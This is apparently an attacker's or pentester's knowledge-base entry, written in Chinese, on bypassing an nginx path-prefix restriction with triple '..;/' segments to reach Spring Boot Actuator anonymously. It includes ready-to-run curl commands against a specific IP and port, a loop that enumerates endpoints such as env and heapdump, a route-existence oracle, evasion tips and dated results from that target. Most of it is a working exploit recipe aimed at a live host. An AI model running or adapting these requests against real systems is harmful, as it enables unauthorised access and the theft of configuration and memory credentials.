# nginx 前缀 ACL + 三重 `..;/` 归一化 → 匿名访问 Spring Boot Actuator

## 一句话
nginx 的 `location /api/v1/v/` 只对**原始 URI** 做前缀匹配，含 `..;/` 的 URI 原样透传；
Spring/Tomcat 先剥离 `;`（path parameter）再解析 `.`/`..` 段，于是
`/api/v1/v/` + N 个 `..;/` 就能把路径 pop 回**应用根**（N = 前缀的路径段数），
从而绕过 nginx 前缀限制，零 Cookie 访问 `/actuator`、`/v3/api-docs` 等根级 handler。

## 前置条件（缺一不可）
1. nginx 只放行某个前缀（本例仅 `/api/v1/v/`），其它前缀在 location 阶段直接断连（curl rc=56 / 0 字节）。
2. nginx 对 URI **不做归一化**（无 `rewrite`、无尾部 URI 的 `proxy_pass`、无 `merge_slashes` 消解），把 `..;/` 原样转给后端。
3. 后端是 Tomcat/Spring（剥 `;` 后再解点段）；Jetty/Undertow 行为不同，需另测。
4. 无需任何 Cookie / token / 账号。
5. 客户端必须能发原始 URI：curl 用 `--path-as-is`；有 TUN/fake-IP/全局代理时再加 `--noproxy '*'`。

## 核心请求（HOST=目标, PORT=端口）
```bash
H=207.56.168.239; P=1793
C="curl -k -sS --noproxy * --path-as-is --max-time 15"

# 0) 阴性对照：直连根路径应被 nginx 断开（rc=56 / 0 字节）
$C "https://$H:$P/" -o /dev/null -w '%{http_code} %{size_download}\n'; echo "rc=$?"
$C "https://$H:$P/actuator/health" -o /dev/null -w '%{http_code} %{size_download}\n'; echo "rc=$?"

# 1) 正控：三个前缀段 → 三个 ..;/ 应回到根，再打一个已知根级/已知存活路由
$C "https://$H:$P/api/v1/v/..;/..;/..;/api/v1/v/ws/info?t=1"
#  期望 200 + {"entropy":...,"origins":["*:*"],"cookie_needed":true,"websocket":true}

# 2) actuator 索引（关键：看媒体类型与 _links）
$C "https://$H:$P/api/v1/v/..;/..;/..;/actuator"
#  期望 200 + Content-Type: application/vnd.spring-boot.actuator.v3+json
#  {"_links":{"self":...,"health":...,"health-path":{"templated":true},"info":...}}

# 3) 逐个验证端点是否真的启用
for e in health info env configprops mappings beans threaddump metrics loggers heapdump; do
  printf '%-12s ' "$e"
  $C "https://$H:$P/api/v1/v/..;/..;/..;/actuator/$e" -o /tmp/b.$e -w '%{http_code} %{size_download} %{content_type}\n'
done
```

## 判据（必须同时成立）
1. 阴性对照失败：直连 `/`、`/actuator/health` 得到 rc=56 / 0 字节（nginx 关连接），而不是 200/404。
2. 正控成立：三重 `..;/` 命中原先只在根下存在的 handler（本例 `/api/v1/v/ws/info` 回到 200 且 JSON 结构正确）。
3. 命中 actuator：`Content-Type: application/vnd.spring-boot.actuator.v3+json` 或 v2，且 body 是 `{"_links":{...}}` / `{"status":"UP"}`。
4. **假阳性排除**：`{"code":401,"msg":"暂未登录或token已经过期"}`（53B）是应用的全局鉴权处理器，不是 actuator；
   同长度同 SHA1 出现在 `/actuator/env` 与不存在的路由上都说明该端点没有 handler。

## 段数 = 前缀层数（本目标实测矩阵）
| 请求 | 结果 | 说明 |
|---|---|---|
| `/api/v1/v/..;/actuator/env` | 404 / 53B | pop 1 层 → `/api/v1/...`，仍在放行前缀内 |
| `/api/v1/v/..;/..;/actuator/env` | 404 / 53B | pop 2 层 → `/api/...` |
| `/api/v1/v/..;/..;/..;/actuator/env` | 404 / 53B（handler 未启用） | pop 3 层 → **根**，路径正确 |
| `/api/v1/v/..;/..;/..;/actuator/health` | **200 / 15B / actuator v3** | 根级 handler 命中 |
| `/api/v1/v/..;/..;/..;/..;/actuator/env` | 400 / 435B Tomcat HTML | 越过根，Tomcat 拒绝 |

路由存在性 oracle（同一 53B 鉴权体）：
```
GET /api/v1/v/..;/v/companySetting/1   -> 200 + 53B  # 路由存在（1 层 pop）
GET /api/v1/v/..;/zz9nonexist9f3a      -> 404 + 53B  # 无 handler
```
状态码差异可用来在业务前缀内做 handler 存在性探测，别被相同 body 骗了。

## 失败时的常见原因（按概率排序）
1. **curl 没加 `--path-as-is`**：客户端自己把 `..;/` 归一化，全部打回原前缀 → 全是 404/401。这是最常见的假阴性。
2. **本机 TUN / fake-IP / 全局代理**：请求被本地代理改写，表现为与直连不一致；加 `--noproxy '*'`（必要时 `--interface` 绑物理网卡、`--resolve` 钉 IP）。
3. **`..;/` 个数不对**：少于前缀段数到不了根；多于段数 → Tomcat 400。先数清 `/api/v1/v/` = 3 段。
4. **nginx 侧做了归一化**：`rewrite`、`proxy_pass https://up/;`（带 URI 部分）、旧版默认 `merge_slashes` 组合，都可能让 nginx 先消解；此时换编码变体 `%2e%2e;` / `..%3b` 逐个对照。
5. **后端不是 Tomcat 系**：Jetty/Undertow/Netty 对 `;` 与点段处理不同，需重测矩阵。
6. **端点真没开**：`management.endpoints.web.exposure.include` 只写了 health,info 时，env/configprops 就是 404，这不代表绕过失败。
7. 反例提醒：单重/双重 `..;/` 在别的前缀型目标上返回统一 401，曾被判为"假穿越"（见 KB 45）；那是 pop 层数不足，**不是手法无效**——务必按前缀段数逐个加层验证。

## 本目标实测结果（2026-11-06）
- `/actuator` → 200 / 399B，`_links` 仅 self、health、health-path、info。
- `/actuator/health` → 200 / `{"status":"UP"}`。
- `/actuator/info` → 200 / `{}`。
- env / configprops / mappings / beans / threaddump / metrics / loggers → 404 / 53B 鉴权体（未启用）；heapdump → 404 头但读体超时（rc=28），判未启用。
- 因此本轮**未泄露 datasource/redis/OSS 凭据**；但一旦运维打开 `env`/`configprops`/`heapdump`，同一绕过即可直接兑现配置/内存凭据 → 服务器权限。

## 关联
- KB 317：nginx→Tomcat `..;/` 跨 context 横向（原理同源，目标类型不同）。
- KB 45：`%2e%2e` 系列必败 + 用不存在路径对照证伪假穿越（pop 层数不足的教训）。

## 复现最小命令
```bash
curl -k -sS --noproxy '*' --path-as-is \
  "https://207.56.168.239:1793/api/v1/v/..;/..;/..;/actuator" \
  -H 'User-Agent: Mozilla/5.0' -H 'Accept: */*'
```